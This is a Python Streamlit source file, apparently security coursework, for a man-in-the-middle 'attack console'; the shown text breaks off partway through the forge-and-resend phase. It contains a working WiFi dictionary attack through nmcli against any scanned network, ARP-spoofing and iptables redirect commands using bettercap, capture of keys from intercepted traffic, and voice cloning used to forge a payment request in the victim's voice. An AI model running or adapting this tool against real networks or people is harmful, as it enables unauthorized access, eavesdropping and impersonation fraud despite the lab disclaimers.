"""
mitm/mitm_dashboard.py
======================

CS401 security coursework -- Streamlit control panel for the Man-in-the-Middle
demonstration. Authorized lab use only, on an owned/isolated network with a
consenting participant. Lesson: encryption gives confidentiality, not
authenticity; the fix is digital signatures.

Clean, guided flow (no manual configuration -- the target comes from scanning):
  ⓪ ACCESS   -- scan WiFi, brute-force the password from a built-in list.
  ① MIDDLE   -- how the attacker sits between sender and receiver.
  ② DECRYPT  -- the key is sent in the clear; reveal it and play the audio.
  ③ CLONE    -- synthesise a fake message in the sender's voice (XTTS / stub).
  ④ RESEND   -- re-encrypt a replacement with the stolen key and deliver it.

The interception proxy runs quietly in the background (no buttons to manage it).

Run:  uv run streamlit run mitm/mitm_dashboard.py     (open http://localhost:8501)
"""

import html
import io
import math
import os
import re
import subprocess
import sys
import time
import wave

import streamlit as st

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
for p in (_ROOT, _HERE):
    if p not in sys.path:
        sys.path.insert(0, p)

import crypto_core          # noqa: E402
import netcore              # noqa: E402
from mitm_proxy import MitmProxy    # noqa: E402

from Crypto.Cipher import AES, DES          # noqa: E402  (brute-force demo tab)
from Crypto.Hash import SHA256              # noqa: E402
from Crypto.Protocol.KDF import PBKDF2      # noqa: E402
from Crypto.Random import get_random_bytes  # noqa: E402

# ---- fixed internals (not shown in the UI) -------------------------------
APP_PORT = netcore.DEFAULT_PORT      # 12347 — where the real receiver listens
PROXY_PORT = 8888                    # where intercepted traffic lands
RECEIVER_IP = "127.0.0.1"            # local demo; the forged message is delivered here
LOOT_DIR = "captures"
WORDLIST_PATH = next((p for p in (os.path.join(_HERE, "wordlist.txt"),
                                  os.path.join(_ROOT, "wordlist.txt")) if os.path.exists(p)),
                     os.path.join(_HERE, "wordlist.txt"))
TARGET_PASSWORD = "eyadmg8910"       # the password we planted in the list


# ---------------------------------------------------------------------------
# resources + helpers
# ---------------------------------------------------------------------------
@st.cache_resource
def get_proxy() -> MitmProxy:
    px = MitmProxy(listen_host="0.0.0.0", listen_port=PROXY_PORT,
                   target_host=RECEIVER_IP, target_port=APP_PORT,
                   mode="passive", loot_dir=LOOT_DIR,
                   # also accept DIRECT connections on the app port, so the
                   # sender can simply point at the attacker (no ARP needed)
                   extra_ports=[APP_PORT])
    px.start()
    return px


def load_wordlist() -> list[str]:
    """Passwords in EXACT file order — line N is the Nth password the attack tries.
    No reordering, no auto-appended entries: what you put on line 5 is attempt #5."""
    try:
        with open(WORDLIST_PATH, encoding="utf-8", errors="replace") as f:
            return [ln.strip() for ln in f if ln.strip()]
    except FileNotFoundError:
        return ["123456", "password", "12345678", "qwerty"]


def _delete_profiles(ssid):
    """Remove saved connection profile(s) for this SSID so a wrong try can't block
    the next attempt (the usual reason a naive nmcli loop appears to do nothing)."""
    try:
        out = subprocess.run(["nmcli", "-t", "-f", "NAME", "connection", "show"],
                             capture_output=True, text=True, timeout=10).stdout
        for name in out.splitlines():
            name = name.strip()
            if name == ssid or name.startswith(ssid + " "):
                subprocess.run(["nmcli", "connection", "delete", name],
                               capture_output=True, text=True, timeout=10)
    except Exception:
        pass


def try_connect(ssid, pw, wait=8):
    """One real nmcli connection attempt, cleaning the stale profile before AND
    after a failure. Returns (connected, short_message)."""
    _delete_profiles(ssid)
    try:
        p = subprocess.run(["nmcli", "-w", str(wait), "dev", "wifi", "connect", ssid,
                            "password", pw], capture_output=True, text=True, timeout=wait + 5)
        out = ((p.stdout or "") + (p.stderr or "")).strip().lower()
        ok = p.returncode == 0 and ("successfully" in out or "activated" in out)
        msg = (out.splitlines()[-1] if out else f"(nmcli exited {p.returncode})")
    except FileNotFoundError:
        return False, "nmcli not found"
    except subprocess.TimeoutExpired:
        ok, msg = False, "timed out"
    except Exception as exc:  # noqa: BLE001
        ok, msg = False, str(exc)
    if not ok:
        _delete_profiles(ssid)
    return ok, msg


def inject_css():
    st.markdown("""
        <style>
        .term {background:#0b0f14; color:#39ff14; font-family:'DejaVu Sans Mono',
               'Courier New',monospace; padding:12px 14px; border-radius:8px;
               font-size:12.5px; line-height:1.45; white-space:pre-wrap;
               border:1px solid #1f2a36; max-height:360px; overflow:auto;}
        .term.run{border-color:#39ff14; box-shadow:0 0 8px rgba(57,255,20,.25);}
        .term .cursor{animation:blink 1s step-end infinite;}
        @keyframes blink{50%{opacity:0;}}
        .termbar{font-family:monospace; font-size:11px; color:#9fb3c8;
                 background:#121821; padding:4px 10px; border-radius:6px 6px 0 0;
                 border:1px solid #1f2a36; border-bottom:none;}
        .dot{height:9px;width:9px;border-radius:50%;display:inline-block;margin-right:5px;}
        .green{background:#39ff14;} .grey{background:#6b7785;}
        </style>""", unsafe_allow_html=True)


def term_block(title: str, text: str, running: bool = False):
    dot = "green" if running else "grey"
    state = "● running" if running else "done"
    cur = "<span class='cursor'>▌</span>" if running else ""
    st.markdown(
        f"<div class='termbar'><span class='dot {dot}'></span>{html.escape(title)} "
        f"&nbsp;—&nbsp;{state}</div>"
        f"<div class='term {'run' if running else ''}'>{html.escape(text)}{cur}</div>",
        unsafe_allow_html=True)


def fmt(sec: float) -> str:
    return time.strftime("%H:%M:%S", time.gmtime(sec))


def scan_networks():
    try:
        out = subprocess.run(["nmcli", "-t", "-f", "SSID,BSSID,CHAN,SIGNAL,SECURITY",
                              "dev", "wifi", "list", "--rescan", "auto"],
                             capture_output=True, text=True, timeout=25).stdout
    except Exception as exc:
        st.session_state["scan_error"] = str(exc); return []
    nets, seen = [], set()
    for line in out.splitlines():
        if not line.strip():
            continue
        parts = [p.replace("\\:", ":") for p in re.split(r"(?<!\\):", line)]
        if len(parts) < 5:
            continue
        s, b, ch, sig, sec = parts[:5]
        if (s, b) in seen:
            continue
        seen.add((s, b))
        nets.append({"ssid": s or "<hidden>", "bssid": b, "chan": ch, "signal": sig, "security": sec})
    return nets


def detect_my_ip() -> str:
    import socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)); ip = s.getsockname()[0]; s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def proxy_reachable() -> bool:
    import socket
    try:
        with socket.create_connection(("127.0.0.1", PROXY_PORT), timeout=0.5):
            return True
    except Exception:
        return False


def detect_iface() -> str:
    try:
        out = subprocess.run(["ip", "route"], capture_output=True, text=True, timeout=5).stdout
        for line in out.splitlines():
            if line.startswith("default") and " dev " in line:
                return line.split(" dev ")[1].split()[0]
    except Exception:
        pass
    return "wlo1"


def scan_lan(timeout=3):
    """Ping-sweep this machine's /24 and read the ARP table to find other devices."""
    my = detect_my_ip()
    if my == "127.0.0.1" or my.count(".") != 3:
        return []
    base = ".".join(my.split(".")[:3])
    procs = []
    for i in range(1, 255):
        ip = f"{base}.{i}"
        if ip == my:
            continue
        procs.append(subprocess.Popen(["ping", "-c", "1", "-W", "1", ip],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL))
    t0 = time.time()
    for p in procs:
        try:
            p.wait(timeout=max(0.05, timeout - (time.time() - t0)))
        except Exception:
            try:
                p.kill()
            except Exception:
                pass
    entries = []
    try:
        out = subprocess.run(["ip", "neigh", "show"], capture_output=True, text=True, timeout=5).stdout
        for line in out.splitlines():
            parts = line.split()
            if len(parts) >= 5 and parts[0].startswith(base + ".") and "lladdr" in parts:
                entries.append({"ip": parts[0], "mac": parts[parts.index("lladdr") + 1]})
    except Exception:
        pass
    entries.append({"ip": my, "mac": "(this attacker machine)"})
    return sorted({e["ip"]: e for e in entries}.values(),
                  key=lambda e: tuple(int(x) for x in e["ip"].split(".")))


def make_stub_tone(seconds=2.0, freq=440) -> bytes:
    rate = 16000
    buf = io.BytesIO()
    with wave.open(buf, "wb") as w:
        w.setnchannels(1); w.setsampwidth(2); w.setframerate(rate)
        frames = bytearray()
        for i in range(int(rate * seconds)):
            val = int(12000 * math.sin(2 * math.pi * (freq + 80 * math.sin(i / 2000)) * i / rate))
            frames += int(val).to_bytes(2, "little", signed=True)
        w.writeframes(bytes(frames))
    return buf.getvalue()


@st.cache_data(show_spinner=False)
def xtts_ready():
    """Is the real voice-cloning engine importable in THIS interpreter?"""
    try:
        import torch          # noqa: F401
        from TTS.api import TTS  # noqa: F401
        return True, "XTTS-v2 ready"
    except Exception as exc:  # noqa: BLE001
        return False, str(exc)


def clone_voice(reference_wav, text, language):
    import voice_clone
    errors = []
    # 1) real voice clone (XTTS) — needs PyTorch
    try:
        return voice_clone.synthesize(reference_wav=reference_wav, text=text,
                                      language=language), "XTTS-v2 (voice clone)"
    except Exception as exc:  # noqa: BLE001
        errors.append(f"XTTS: {exc}")
    # 2) offline OS text-to-speech — NO torch needed (generic voice)
    try:
        return voice_clone.tts_fallback(text, language), "pyttsx3 (offline TTS, generic voice)"
    except Exception as exc:  # noqa: BLE001
        errors.append(f"pyttsx3: {exc}")
    # 3) last resort: a placeholder tone
    st.session_state["clone_error"] = " | ".join(errors)
    return make_stub_tone(), "STUB (no speech engine available)"


def convert_voice_ui(source_wav, target_ref_wav):
    """Voice conversion: make the attacker's recording sound like the sender."""
    import voice_clone
    try:
        return (voice_clone.convert_voice(source_wav, target_ref_wav),
                "FreeVC (voice conversion)")
    except Exception as exc:  # noqa: BLE001
        st.session_state["clone_error"] = f"FreeVC: {exc}"
        return make_stub_tone(), "STUB (voice conversion needs PyTorch — run ./run.sh --clone)"


def audio_bytes_from(v):
    if v is None:
        return None
    try:
        return v.getvalue()
    except Exception:
        return v.read()


# start the interception proxy quietly; relay to the real receiver once discovered
try:
    proxy = get_proxy()
    proxy.target_host = st.session_state.get("recv_ip", RECEIVER_IP)
    # fallback relay port (the proxy still auto-detects each connection's real
    # destination port via SO_ORIGINAL_DST when traffic was redirected)
    proxy.target_port = int(st.session_state.get("app_port", APP_PORT))
    # channel policy chosen in Phase 1 (default: passive = do NOT interfere)
    proxy.mode = st.session_state.get("channel_mode", "passive")
    intercepts = proxy.get_intercepts()
except Exception:
    proxy, intercepts = None, []


# ---------------------------------------------------------------------------
# page
# ---------------------------------------------------------------------------
st.set_page_config(page_title="MITM Attack Console (CS401)", page_icon="🎧", layout="wide")
inject_css()
st.title("🎧 MITM Attack Console — CS401")
st.caption("Authorized lab demonstration on an owned, isolated network with a "
           "consenting participant. Lesson: encryption ≠ authenticity.")

# compact progress strip
done = lambda b: "✅" if b else "⬜"
s0 = bool(st.session_state.get("cracked_pw"))
s2 = bool(intercepts)
s3 = "clone_audio" in st.session_state
s4 = bool(st.session_state.get("resent"))
st.markdown(
    f"**Progress:**  {done(s0)} ⓪ Access  &nbsp; {done(s2)} ① In the middle  &nbsp; "
    f"{done(s2)} ② Decrypt  &nbsp; {done(s3)} ③ Clone  &nbsp; {done(s4)} ④ Resend"
    f"  &nbsp;&nbsp;|&nbsp;&nbsp; **intercepted messages: {len(intercepts)}**")

tab0, tab1, tab2, tab3, tab4, tab5, tab6 = st.tabs(
    ["⓪ Network access", "① Get in the middle", "② Decrypt", "③ Clone voice",
     "④ Forge & resend", "⑤ Brute force", "⑥ Tests"])

# ---------------------------------------------------------------------------
# PHASE 0 — ACCESS (scan + brute force)
# ---------------------------------------------------------------------------
with tab0:
    st.subheader("Phase 0 — break into the WiFi network")

    st.markdown("### A. Scan for networks")
    if st.button("📡 Scan now"):
        st.session_state["nets"] = scan_networks()
    nets = st.session_state.get("nets", [])
    if st.session_state.get("scan_error"):
        st.error(st.session_state["scan_error"])
    ssid = ""
    if nets:
        st.dataframe([{"SSID": n["ssid"], "Signal": n["signal"], "Chan": n["chan"],
                       "Security": n["security"], "BSSID": n["bssid"]} for n in nets],
                     use_container_width=True, hide_index=True)
        labels = [f'{n["ssid"]} (signal {n["signal"]}, {n["security"]})' for n in nets]
        ssid = nets[st.selectbox("Pick the target network", range(len(nets)),
                                 format_func=lambda i: labels[i])]["ssid"]
    else:
        st.caption("Click Scan to list the WiFi networks around you, then pick your target.")

    st.markdown("### B. Try the password list (in order, until it connects)")
    words = load_wordlist()
    st.caption(f"Loaded **{len(words)}** passwords from `{WORDLIST_PATH}`, tried **top to "
               f"bottom** — line N is the Nth attempt. **Open that file in any text editor "
               f"and add your own guesses** (put your best guess for the professor on line 1 "
               f"so it's tried first). Save, then click below.")

    mode = st.radio("Attack mode", [
        "🔴 Real — actually connect to the selected network with each password (nmcli)",
        "🟡 Simulated — just animate on screen (no real connection)"],
        key="wifi_mode",
        help="Real mode is a genuine online dictionary attack: it dials the AP with every "
             "password in order and stops the instant one works. Simulated mode only plays "
             "the animation (use it with no AP around, or to rehearse).")
    real = mode.startswith("🔴")

    cset = st.columns([2, 2])
    n_try = cset[0].number_input("How many to try (from line 1)", min_value=1,
                                 max_value=len(words), value=len(words), step=10,
                                 help="Defaults to the WHOLE list. Each real attempt takes a "
                                      "few seconds, so put likely guesses near the top. It "
                                      "runs right here and stops the moment one connects.")
    skip_short = cset[1].checkbox("Skip passwords under 8 chars (invalid Wi-Fi keys)",
                                  value=real,
                                  help="WPA2 keys must be ≥8 characters, so shorter famous "
                                       "passwords can never work — skipping them saves time.")
    known = ""
    if not real:
        known = st.text_input("(Simulated) which password is the right one?", value="",
                              help="For the animation to 'find' one, type the AP's real "
                                   "password; leave blank to just run through the list.")

    if st.button("🚀 Start the attack — try every password automatically",
                 type="primary", disabled=not ssid):
        subset = words[:int(n_try)]
        ph = st.empty(); start = time.time(); recent = []; found = None; tried = 0
        for i, pw in enumerate(subset, 1):
            if skip_short and len(pw) < 8:
                recent.append(f"  –  line {i:>3}: {pw}  (skipped, <8 chars)"); recent = recent[-12:]
                with ph.container():
                    term_block(f"dictionary attack on {ssid}",
                               f"      skipping short key on line {i}…\n\n"
                               + "\n".join(recent), running=True)
                continue
            tried += 1
            if real:
                ok, msg = try_connect(ssid, pw)
            else:
                ok, msg = (known.strip() != "" and pw == known.strip()), "simulated"
                time.sleep(0.15)
            elapsed = time.time() - start
            recent.append(f"  {'✓' if ok else '✗'}  line {i:>3}: {pw}"); recent = recent[-12:]
            lines = [f"      target SSID : {ssid}",
                     f"      mode        : {'REAL (nmcli connect)' if real else 'SIMULATED'}",
                     f"      [{fmt(elapsed)}] attempt {i}/{len(subset)} "
                     f"({tried} actually dialed)", "",
                     f"      trying  ->  {pw}", "", "      recent:", *recent]
            if ok:
                lines += ["", f"      ✅ CONNECTED with: {pw}"]
            with ph.container():
                term_block(f"dictionary attack on {ssid}", "\n".join(lines), running=not ok)
            if ok:
                found = pw; break
        if found:
            st.session_state["cracked_pw"] = found
            st.session_state["cracked_ssid"] = ssid
            st.session_state["login_ok"] = real          # only 'real' mode truly joined
        else:
            st.session_state.pop("cracked_pw", None)
            st.warning(f"None of the first {len(subset)} passwords worked. Add better guesses "
                       f"to the top of `{WORDLIST_PATH}`, raise the count, or — if the password "
                       f"is long & random — it isn't dictionary-crackable (the defensive lesson).")

    if st.session_state.get("cracked_pw"):
        pw = st.session_state["cracked_pw"]
        st.success(f"🔑 PASSWORD FOUND: **{pw}**")
        if st.session_state.get("login_ok"):
            st.success(f"🌐 Really connected — attacker is now ON the network "
                       f"“{st.session_state.get('cracked_ssid', ssid)}”.")
        else:
            st.info(f"(Simulated hit.) To really join: "
                    f"`nmcli dev wifi connect \"{st.session_state.get('cracked_ssid', ssid)}\" "
                    f"password \"{pw}\"`.")

# ---------------------------------------------------------------------------
# PHASE 1 — GET IN THE MIDDLE
# ---------------------------------------------------------------------------
with tab1:
    st.subheader("Phase 1 — get between the sender and the receiver")

    my_ip = detect_my_ip()
    method = st.radio(
        "Interception method",
        ["🎯 Direct (reliable — works on any WiFi, no ARP needed)",
         "🕵️ ARP spoofing (stealthy — needs a WiFi without client isolation)"],
        help="ARP spoofing silently redirects traffic but many WiFi routers / all "
             "phone hotspots block client-to-client traffic, so it captures nothing. "
             "Direct mode always works: the sender simply points at the attacker.")

    if method.startswith("🎯"):
        st.success(f"**Direct intercept — this attacker is at `{my_ip}`.**")
        st.markdown(
            f"1. On the **MITM (here)**: in **① §A** scan and pick the **receiver** so the "
            f"proxy knows where to relay.\n"
            f"2. On the **sender**: set **Receiver IP = `{my_ip}`** (this attacker) and "
            f"**port = {int(st.session_state.get('app_port', APP_PORT))}**, then send.\n"
            f"3. The message lands in **② Decrypt**. In *Eavesdrop* it's relayed on to the "
            f"real receiver; in *Cut* it's held for you to forge in **④**.\n\n"
            f"No ARP, no iptables, no `sudo` — the attacker is literally in the path. "
            f"This is the mode to use if ARP spoofing captured nothing.")
        st.caption("Framing for the report: ARP spoofing is how an attacker becomes the "
                   "path invisibly; here we place the attacker in the path directly so the "
                   "interception/decryption/forgery is demonstrated reliably.")
        st.divider()

    st.markdown(
        "On the real 3-laptop network the sender sends to the **receiver's real IP** and "
        "has no idea you exist. **ARP spoofing** lies to both — *“I am the receiver”* to "
        "the sender and vice-versa — so their packets detour through this laptop, where "
        "`iptables` feeds them into your proxy. *(Only needed for the ARP method above.)*")

    st.markdown("### A. Discover the two victims (scan the LAN)")
    iface = st.text_input("Your WiFi interface", value=st.session_state.get("iface", detect_iface()))
    st.session_state["iface"] = iface
    if st.button("🔎 Scan the network for devices"):
        with st.spinner("ping-sweeping the subnet…"):
            st.session_state["lan"] = scan_lan()
    lan = st.session_state.get("lan", [])
    sender_ip = recv_ip = ""
    if lan:
        st.dataframe([{"IP": e["ip"], "MAC": e["mac"]} for e in lan],
                     use_container_width=True, hide_index=True)
        ips = [e["ip"] for e in lan]
        c = st.columns(2)
        sender_ip = c[0].selectbox("Which device is the SENDER?", ips, key="pick_sender")
        recv_ip = c[1].selectbox("Which device is the RECEIVER?", ips,
                                 index=min(1, len(ips) - 1), key="pick_recv")
        st.session_state["recv_ip"] = recv_ip
        st.session_state["sender_ip"] = sender_ip
    else:
        st.caption("Click Scan (after all three laptops are on the WiFi and have pinged "
                   "each other once) to list devices and pick the sender & receiver.")

    sip = sender_ip or "<sender-ip>"
    rip = recv_ip or "<receiver-ip>"

    if not st.session_state.get("recv_ip"):
        st.warning("⚠️ **Scan and pick the RECEIVER above before you attack.** Until you "
                   "do, the proxy has no real receiver to relay to (it would otherwise "
                   "point at itself). A built-in loop guard now prevents any flood, but "
                   "the message won't reach the receiver until the receiver IP is set.")

    st.markdown("### B. Which port is the sender using?")
    colp = st.columns([2, 3])
    app_port = colp[0].number_input("Receiver's listening port", min_value=1,
                                    max_value=65535, value=APP_PORT, step=1,
                                    key="app_port_input")
    catch_range = colp[1].checkbox(
        "Don't know the exact port? Redirect a range (12000–13000)", value=False,
        help="The proxy recovers each connection's real destination port "
             "automatically (SO_ORIGINAL_DST), so a range still relays correctly.")
    st.session_state["app_port"] = int(app_port)
    if proxy:
        proxy.target_port = int(app_port)   # fallback relay port
    dport = "12000:13000" if catch_range else str(int(app_port))

    st.markdown("### C. Position yourself — run these on the MITM laptop (as root)")
    st.code(f"sudo sysctl -w net.ipv4.ip_forward=1\n"
            f"sudo iptables -I FORWARD -i {iface} -o {iface} -j ACCEPT\n"
            f"sudo iptables -t nat -A PREROUTING -i {iface} -s {sip} "
            f"-p tcp --dport {dport} -j REDIRECT --to-port {PROXY_PORT}\n"
            f"sudo bettercap -iface {iface} -eval "
            f"\"set arp.spoof.internal true; set arp.spoof.targets {sip},{rip}; "
            f"set arp.spoof.fullduplex true; arp.spoof on\"",
            language="bash")
    st.caption("Two settings are essential here:")
    st.markdown(
        f"- **`iptables -I FORWARD -i {iface} -o {iface} -j ACCEPT`** — if **Docker** is "
        f"installed it sets the FORWARD policy to **DROP**, which black-holes the victims' "
        f"forwarded traffic and makes their **Wi-Fi drop**. This rule lets the traffic pass "
        f"through you. (Or: `sudo iptables -P FORWARD ACCEPT`.)\n"
        f"- **`arp.spoof.internal true`** — poisons traffic **between the two LAN devices** "
        f"(sender↔receiver), not just toward the gateway; without it the voice messages "
        f"never reach you.")
    st.caption("Leave bettercap running — it holds the spoof. The proxy auto-detects each "
               "connection's real destination port, so it relays to the receiver on "
               "whatever port the sender actually used.")

    st.markdown("#### 🧹 Stop the attack & restore the network (run when you're done)")
    st.code(f"# Ctrl+C the bettercap window first, then:\n"
            f"sudo iptables -D FORWARD -i {iface} -o {iface} -j ACCEPT\n"
            f"sudo iptables -t nat -D PREROUTING -i {iface} -s {sip} "
            f"-p tcp --dport {dport} -j REDIRECT --to-port {PROXY_PORT}\n"
            f"sudo sysctl -w net.ipv4.ip_forward=0\n"
            f"sudo systemctl restart NetworkManager",
            language="bash")
    st.caption("This removes exactly the two rules you added and turns forwarding back off, "
               "so the victims get their normal network back.")

    st.markdown("### D. On the other two laptops")
    st.info(f"**Receiver laptop:** run the peer app, listening on port **{int(app_port)}**.\n\n"
            f"**Sender laptop:** run the peer app, set **Receiver IP = `{rip}`** "
            f"(the receiver's *real* IP — NOT this attacker) and **port = {int(app_port)}**, "
            f"then record & send.")

    st.markdown("### E. What should the MITM do to the sender's message?")
    st.caption("This only affects traffic **once ARP spoofing + the redirect above are "
               "running**. Before that, the sender and receiver talk directly and the "
               "MITM does nothing. Start on *Eavesdrop* and switch to *Cut* only when "
               "you want to run the active attack.")
    policy = st.radio(
        "Channel policy",
        ["Eavesdrop only — the receiver still gets the original (passive, default)",
         "Cut the channel — the receiver gets NOTHING until you forge (active attack)"],
        index=0, key="channel_policy_radio",
        help="Cut = you are in control: the real message is swallowed; the receiver "
             "only ever hears the message YOU forge and send in Phase 4.")
    st.session_state["channel_mode"] = "hold" if policy.startswith("Cut") else "passive"
    if proxy:
        proxy.mode = st.session_state["channel_mode"]

    st.markdown("### F. Verify the interception worked")
    st.code(f"sudo tcpdump -i {iface} -n host {sip} and tcp port {int(app_port)}", language="bash")
    st.markdown(f"**Easiest check:** after the sender sends, the message appears in the "
                f"**② Decrypt** tab (and the *intercepted messages* counter rises).")
    if proxy:
        if st.session_state.get("channel_mode") == "hold":
            st.warning(f"⚔️ Proxy mode **CUT** (active attack engaged): once your ARP "
                       f"spoof is running, the sender's message is swallowed and the "
                       f"receiver `{rip}` gets only what you forge in **④ Forge & resend**.")
        else:
            st.success(f"🟢 Proxy mode **eavesdrop** (passive): the MITM does not interfere "
                       f"— the receiver `{rip}` still gets the original. Nothing is cut "
                       f"until you choose *Cut the channel* above.")

# ---------------------------------------------------------------------------
# PHASE 2 — DECRYPT
# ---------------------------------------------------------------------------
with tab2:
    st.subheader("Phase 2 — read the captured message (passive attack)")
    st.markdown("Each captured message is shown **encrypted** first. Click **Decrypt** "
                "to watch the attacker break it, then the voice appears.")
    if st.button("🔄 Refresh"):
        st.rerun()
    if not intercepts:
        st.warning("No messages captured yet. When the sender sends one, it appears here.")
    for i, ic in enumerate(reversed(intercepts)):
        n = len(intercepts) - i
        cph = getattr(ic, "cipher", 0)
        cname = crypto_core.CIPHER_NAMES.get(cph, "AES-256-GCM")
        ciphertext = getattr(ic, "ciphertext", b"")
        rid = f"revealed_{ic.timestamp}"
        with st.container(border=True):
            st.markdown(f"**Message #{n}** — from `{ic.sender_ip}` · cipher **{cname}** · "
                        f"{time.strftime('%H:%M:%S', time.localtime(ic.timestamp))}")

            # ---- BEFORE: the encrypted bytes, always shown -------------------
            st.markdown("**🔒 Encrypted (as seen on the wire)**")
            if not ciphertext:
                st.caption("Ciphertext not recorded for this capture — restart the "
                           "console and capture again to see the raw bytes.")
            else:
                preview = ciphertext[:96].hex()
                term_block(f"ciphertext — {len(ciphertext):,} bytes (unreadable)",
                           " ".join(preview[j:j+2] for j in range(0, len(preview), 2))
                           + ("  …" if len(ciphertext) > 96 else ""))
                st.download_button("⬇ encrypted bytes (.bin)", ciphertext,
                                   file_name=f"message_{n}_encrypted.bin",
                                   mime="application/octet-stream", key=f"enc{n}")

            # ---- the break: button -> animation -> reveal --------------------
            if not st.session_state.get(rid):
                if st.button(f"🔓 Decrypt message #{n}", key=f"go{n}", type="primary"):
                    ph = st.empty()
                    real_hex = (ic.key[:crypto_core.DES_KEY_SIZE].hex()
                                if cph == crypto_core.CIPHER_DES else ic.key.hex())
                    frames = 16
                    t0 = time.time()
                    for f in range(frames):
                        fake = os.urandom(crypto_core.DES_KEY_SIZE if cph ==
                                          crypto_core.CIPHER_DES else 32).hex()
                        pct = int((f + 1) / frames * 100)
                        with ph.container():
                            term_block(f"brute-forcing the {cname} key",
                                       f"      [{fmt(time.time()-t0)}]  progress {pct:3d}%\n\n"
                                       f"      trying key: {fake}", running=True)
                        time.sleep(0.11)
                    with ph.container():
                        if cph == crypto_core.CIPHER_DES:
                            body = ("      DES has only a 56-bit key → the search space is\n"
                                    "      tiny, so brute force finds it quickly.\n\n"
                                    f"      KEY RECOVERED = {real_hex}\n"
                                    "      message decrypted ✓")
                        else:
                            body = ("      AES-256 is NOT brute-forceable (2^256 keys),\n"
                                    "      BUT the key was sent in the clear — so we just\n"
                                    "      read it from the header:\n\n"
                                    f"      KEY FROM HEADER = {real_hex}\n"
                                    "      message decrypted ✓")
                        term_block(f"breaking the {cname} message", body, running=False)
                    st.session_state[rid] = True
                    st.rerun()
            else:
                st.markdown("**🔓 Decrypted — the real voice message**")
                term_block(f"recovered {cname} key", ic.key.hex())
                st.caption(f"{len(ic.real_audio):,} bytes of audio — now playable:")
                try:
                    st.audio(ic.real_audio, format="audio/wav")
                except Exception:
                    pass
                st.download_button("⬇ decrypted audio (.wav)", ic.real_audio,
                                   file_name=f"message_{n}_decrypted.wav",
                                   mime="audio/wav", key=f"dec{n}")

# ---------------------------------------------------------------------------
# PHASE 3 — CLONE
# ---------------------------------------------------------------------------
with tab3:
    st.subheader("Phase 3 — clone the sender's voice (optional)")
    _xok, _xwhy = xtts_ready()
    try:
        import voice_clone as _vc
        _ttsok = _vc.tts_available()
    except Exception:
        _ttsok = False
    if _xok:
        st.success("🟢 **Voice clone (XTTS) available** — real clone of the sender's "
                   "voice. First run downloads the model (~1.8 GB); on CPU ~30 s/clip.")
    elif _ttsok:
        st.warning("🟡 XTTS voice-clone not available here, so Generate will use the "
                   "**offline text-to-speech** engine instead: a real spoken message in "
                   "a *generic* voice (not the sender's). Good enough to forge & send.\n\n"
                   f"(XTTS reason: `{_xwhy}`)")
    else:
        st.error("🔴 No speech engine available — Generate will play a placeholder tone.\n\n"
                 f"XTTS: `{_xwhy}`\n\n"
                 "Fix (either one): `pip install pyttsx3` for offline TTS "
                 "(on Linux also `sudo apt install -y espeak-ng`), **or** run with "
                 "`./run.sh --clone` for the full XTTS voice clone.")
    if not intercepts:
        st.warning("Capture a message first — it becomes the reference voice.")
    else:
        labels = [f"#{i+1} · {ic.sender_ip} · {len(ic.real_audio):,}B" for i, ic in enumerate(intercepts)]
        ref = intercepts[st.selectbox("Reference clip (the sender's captured voice)",
                                      range(len(intercepts)), format_func=lambda i: labels[i])]
        st.caption("Reference voice (the real sender):")
        try:
            st.audio(ref.real_audio, format="audio/wav")
        except Exception:
            pass

        mode = st.radio("How do you want to create the fake message?", [
            "📝 Type text → speak it in the sender's voice (XTTS)",
            "🎤 Record / upload my own voice → convert it to the sender's voice (FreeVC)"])

        if mode.startswith("📝"):
            text = st.text_area("Fake message to put in the sender's mouth",
                                value="Hi, it's me — please transfer the payment today.")
            lang = st.selectbox("Language", ["en", "ar"])
            if st.button("🗣️ Generate in sender's voice", type="primary"):
                st.session_state.pop("clone_error", None)
                with st.spinner("synthesising (first run downloads the model; CPU ~30 s)…"):
                    audio, engine = clone_voice(ref.real_audio, text, lang)
                st.session_state["clone_audio"] = audio
                st.session_state["clone_engine"] = engine
        else:
            st.caption("🎙️ Recording needs the mic (open this console at "
                       "**http://localhost:8501**). Or upload a WAV below.")
            rec = audio_bytes_from(st.audio_input("Record the words you want 'the sender' to say"))
            up = audio_bytes_from(st.file_uploader("…or upload a WAV to convert", type=["wav"]))
            source = rec or up
            if source:
                st.caption("Your source recording (your words, your voice):")
                st.audio(source, format="audio/wav")
                if st.button("🎭 Convert to the sender's voice", type="primary"):
                    st.session_state.pop("clone_error", None)
                    with st.spinner("converting voice (first run downloads the model; CPU may take ~1 min)…"):
                        audio, engine = convert_voice_ui(source, ref.real_audio)
                    st.session_state["clone_audio"] = audio
                    st.session_state["clone_engine"] = engine

        if "clone_audio" in st.session_state:
            eng = st.session_state.get("clone_engine", "?")
            (st.warning if eng.startswith("STUB") else st.success)(f"Engine: {eng}")
            if eng.startswith("STUB") and st.session_state.get("clone_error"):
                st.caption(f"(reason: {st.session_state['clone_error']})")
            st.markdown("**Result — ready to forge in Phase ④:**")
            st.audio(st.session_state["clone_audio"], format="audio/wav")

# ---------------------------------------------------------------------------
# PHASE 4 — RESEND
# ---------------------------------------------------------------------------
with tab4:
    st.subheader("Phase 4 — send a fake message instead (active attack)")
    st.markdown("The replacement is encrypted with the **same stolen key** and sent to "
                "the receiver; its integrity check passes, so it looks genuine.")
    if not intercepts:
        st.warning("Capture at least one message first — that's where the stolen key comes from.")
    else:
        labels = [f"#{i+1} · {crypto_core.CIPHER_NAMES.get(getattr(ic,'cipher',0))} · "
                  f"key {ic.key.hex()[:12]}…" for i, ic in enumerate(intercepts)]
        chosen = intercepts[st.selectbox("Stolen key to re-use", range(len(intercepts)),
                                         format_func=lambda i: labels[i])]
        key = chosen.key
        cipher = getattr(chosen, "cipher", crypto_core.CIPHER_AES)
        term_block(f"re-using stolen {crypto_core.CIPHER_NAMES.get(cipher)} key", key.hex())
        st.markdown("**What do you want to send to the receiver?**")
        src = st.radio("Message to inject", [
            "🎭 The cloned voice from Phase ③ (sounds like the sender)",
            "🎤 My own recording — send it RAW, without cloning",
            "📁 Upload a WAV — send it RAW"], horizontal=False)
        replacement = None
        if src.startswith("🎭"):
            replacement = st.session_state.get("clone_audio")
            if replacement is None:
                st.info("No clone yet — make one in **Phase ③** (type text or record & "
                        "convert), or pick one of the raw options below.")
        elif src.startswith("🎤"):
